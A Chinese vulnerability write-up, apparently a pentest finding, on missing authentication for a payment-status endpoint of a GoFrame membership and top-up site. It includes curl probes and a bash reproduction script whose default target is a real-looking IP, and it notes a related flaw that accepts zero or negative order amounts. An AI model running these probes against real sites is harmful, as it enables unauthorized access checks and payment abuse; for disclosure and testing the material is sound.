# 38300 会员/代充站 /frontend-api/checkPayStatus 鉴权中间件漏挂（订单支付状态 oracle）

## 0. 适用面与前置

- 目标形态：自研会员/代充站，`Server: GoFrame HTTP Server`，路由前缀 `/frontend-api/*`，会话头族 `share-session` / `share-device`（本端点不需要）。
- 前置条件：**零账号 / 零 Cookie / 零 Authorization / 零 device-id**；只需一个 tradeNo 形态的字符串。
- 纪律：只打「自己造的不存在单号」+「自有真实单号」两种。不要枚举他人订单。
- 通道：必须 `curl --noproxy '*'` 直连源站。走平台 mitm / 本机 HTTP 代理会改写响应或直接得到 401 假阴性。
- 节奏：串行，间隔 ≥3s。

## 1. 三发定型（缺一不可）

### 1.0 同前缀鉴权基线（先做，用于排除「全站放行」）

```http
POST /frontend-api/getme HTTP/1.1
Host: <IP>:38300
Content-Type: application/x-www-form-urlencoded

{}
```

期望：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"code":401,"msg":"Token为空，请重新登录","data":null}      # 62B
```

说明：该前缀下 28 条端点（getme / getWithdrawPage / payment/history / create/qrcode /
withdrawals/apply / getPaymentList / calc-amount 等）匿名一律返回这同一封 62B 401 信封
⇒ 前缀本身挂了鉴权中间件。

> 注意：HTTP 状态码是 200，401 在**业务信封**里。判鉴权不要只看 HTTP code。

### 1.1 主判据：匿名直达业务 handler

```bash
curl -sS -m 20 --noproxy '*' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36' \
  -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'out_trade_no=zz96405nope&trade_no=zz96405nope&trade_status=TRADE_SUCCESS&money=0.01&sign=zz96405badsign&sign_type=MD5&pid=zz96405' \
  -D resp.hdr -o resp.bin -w '%{http_code} %{size_download}\n' \
  'http://<IP>:38300/frontend-api/checkPayStatus'
```

期望（不带任何 Cookie / Bearer / device-id）：

```http
HTTP/1.1 200 OK
Server: GoFrame HTTP Server
Content-Type: application/json
Trace-Id: <存在>

{"code":0,"msg":"没有找到订单号"}        # 40B
```

判据：拿到的是**业务 JSON 信封**而不是 1.0 的 401 信封 ⇒ 已越过鉴权进入 handler。
（本例 `sign=zz96405badsign` 是假签名，说明连验签都没有前置——但本条只主张鉴权漏挂。）

### 1.2 分支切换：证明 handler 真查了订单表

把单号换成**自有**真实未付单（同站 requestPay 现建即可，形如 `A20261112075947rciL`：

```bash
curl -sS -m 20 --noproxy '*' -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'out_trade_no=A20261112075947rciL' \
  -o b2.bin -w '%{http_code} %{size_download}\n' \
  'http://<IP>:38300/frontend-api/checkPayStatus'
```

期望：

```json
{"code":0,"msg":"未支付"}      # 28B
```

判据：40B「没有找到订单号」 vs 28B「未支付」——文案与字节长度**互不重叠**，
说明 handler 真实执行了订单查询，不是固定兜底文案，也不是请求回显。

## 2. 判读速查

| 输入 | 期望结果 | 结论 |
|---|---|---|
| 同前缀 getme，匿名 | 200 / 62B `{"code":401,"msg":"Token为空，请重新登录"}` | 前缀鉴权在位（基线） |
| checkPayStatus，自造不存在单号 | 200 / 40B `{"code":0,"msg":"没有找到订单号"}` | 鉴权漏挂，进入 handler |
| checkPayStatus，自有未付单号 | 200 / 28B `{"code":0,"msg":"未支付"}` | handler 真查库，构成状态 oracle |
| 同前缀 28 条其余端点，匿名 | 全部 62B 同一 401 信封 | 排除「全站放行」 |

## 3. 常见假阴性 / 假阳性

- **假阴性**：走了本机或平台代理 → 响应被改写、TLS 被掐断、或直接回 401/000。必须 `--noproxy '*'`。
- **假阴性**：响应头没有 `Server: GoFrame HTTP Server` → 可能打到了别的上游/前置，先做根级 404 基线
  （GoFrame 根级随机路径通常 404 / 9B）确认是本进程。
- **假阳性**：只发了 2.0 那一发就下结论。若站点全站免鉴权，则任何端点都能出业务 JSON——
  必须用 1.0 的同前缀对照把「个股漏挂」和「全站放行」分开。
- **假阳性**：只用了不存在单号。固定兜底文案也会回「没有找到订单号」，必须再补 1.2 的真实单号分支做差分。
- **路由不存在**：前缀级 catch-all 在 GoFrame 上很常见（如 `/api/v1` 会 302 到 /user-new/），
  单纯「根级 404」不足以判断某前缀已注册；这里以「同前缀 28 条统一 401 信封 + 本端点业务 JSON」作为强证据。

## 4. 单号空间与可行性上限（诚实标注）

tradeNo 形如 `A + yyyyMMddHHmmss(14 位) + 4 位 [A-Za-z0-9]`，随机段 62^4 ≈ 1.48e7。
单秒窗口穷尽需 ~1.5e7 次请求，串行 3s/发不可行、并发也受目标承载限制 —— **实际不可枚举**。
本端点的真实能力 = 「已知 trade_no 的是否存在 / 是否未支付」二值查询。

## 5. 影响与定级

定 **low**：单请求只能确认某个已知 trade_no 是否存在/是否未付，读不到金额/用户/权益等其它字段，也不能改状态。

真实风险是两点叠加：
1. 与同站 `requestPay` 建单侧金额零校验（符号 / 下限 / 精度 / 必填性全不校验，可建 0 元或负值真实支付单）
   组合，形成**零凭据「下单 → 轮询」自动化观测闭环**：验证者不注册账号也能确认自己下的单是否被支付。
2. 该端点与同前缀 28 条的鉴权口径不一致，属鉴权中间件**逐 handler 挂载**的实现缺陷；
   同站 gemini/loginToken、grok/carpage、getClaudeLoginUrl 等族均同类漏挂，说明存在系统性遗漏面。

## 6. 复现脚本

```bash
#!/usr/bin/env bash
# 用法: bash checkpaystatus_probe.sh http://<IP>:38300 [自有真实未付单号]
set -u
B="${1:?base url, e.g. http://152.53.231.189:38300}"
OWN="${2:-}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
NOPE="zz$(date +%s)nope"

post() {  # $1=path  $2=data
  curl -sS -m 20 --noproxy '*' -A "$UA" -X POST \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data "$2" -D ./cp.hdr -o ./cp.bin \
    -w '[%{http_code} %{size_download}B] ' "$B$1"
  echo; cat ./cp.bin; echo
  grep -i -E '^(Server|Content-Type|Trace-Id):' ./cp.hdr || true
}

echo '=== 0) 同前缀鉴权基线（期望 200/62B code:401 Token为空）'
post /frontend-api/getme '{}'
sleep 3

echo '=== 1) 主判据：不存在单号（期望 200/40B 没有找到订单号）'
post /frontend-api/checkPayStatus \
  "out_trade_no=$NOPE&trade_no=$NOPE&trade_status=TRADE_SUCCESS&money=0.01&sign=zzbadsign&sign_type=MD5&pid=zz"
sleep 3

if [ -n "$OWN" ]; then
  echo '=== 2) 分支切换：自有真实未付单（期望 200/28B 未支付）'
  post /frontend-api/checkPayStatus "out_trade_no=$OWN"
else
  echo '=== 2) 跳过：未提供自有单号（缺这一发无法证明 handler 真查库）'
fi
```

## 7. 证伪条件

出现以下任一即本条不成立：
- 匿名请求 checkPayStatus 返回 401 / 62B「Token为空」或与同前缀一致的信封；
- 匿名响应与带自有合法 Bearer 时逐字节相同且完全不含订单状态语义；
- 换真实未付单后仍回到「没有找到订单号」同一文案（说明是固定兜底，不是查库）。